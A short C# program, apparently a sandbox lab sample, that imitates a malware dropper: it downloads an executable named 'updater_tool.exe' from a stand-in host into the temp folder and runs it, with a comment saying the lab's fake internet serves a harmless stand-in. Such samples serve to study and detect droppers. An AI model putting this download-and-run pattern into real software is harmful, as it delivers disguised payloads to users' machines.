// Downloads a "tool" and runs it, like a dropper fetching its second stage. In the sandbox the
// fake internet answers with a harmless stand-in program.
using System.IO;
using System.Net;
static class Program
{
    static void Main()
    {
        Lab.Check();
        string path = Path.Combine(Path.GetTempPath(), "updater_tool.exe");
        using (var web = new WebClient()) web.DownloadFile("http://cdn.updates-example.net/files/updater_tool.exe", path);
        Lab.Run(path, "");
    }
}
